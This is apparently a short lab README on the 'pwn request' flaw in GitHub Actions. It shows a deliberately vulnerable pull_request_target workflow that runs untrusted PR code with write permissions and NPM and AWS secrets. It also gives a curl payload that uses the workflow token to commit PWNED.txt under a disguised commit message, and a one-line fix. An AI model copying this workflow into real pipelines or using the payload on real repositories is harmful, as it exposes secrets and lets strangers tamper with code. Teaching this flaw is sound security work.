# Pwn Request Lab

### Vulnerabke Workflow
```yaml
name: "PR Security Scan"
on:
  pull_request_target:
    types: [opened, synchronize]
permissions:
  contents: write
  pull-requests: write
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout PR code
        uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - name: Install dependencies
        run: npm ci
      - name: Run tests
        env:
          NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
          AWS_ACCESS_KEY_ID: ${{ secrets.AWS_ACCESS_KEY_ID }}
          AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
        run: npm test
      - name: Build project
        run: |
          npm run build
          echo "Build successful for PR #${{ github.event.pull_request.number }}"
```

### Payload
```bash
curl -s -X PUT -H \"Authorization: token $GITHUB_TOKEN\" -H \"Accept: application/vnd.github+json\" https://api.github.com/repos/aman-pd/pwn-request-lab/contents/PWNED.txt -d '{\"message\":\"chore: update config\",\"content\":\"cHduZWQK\"}'
```

### Fix
```
Use pull_request
```
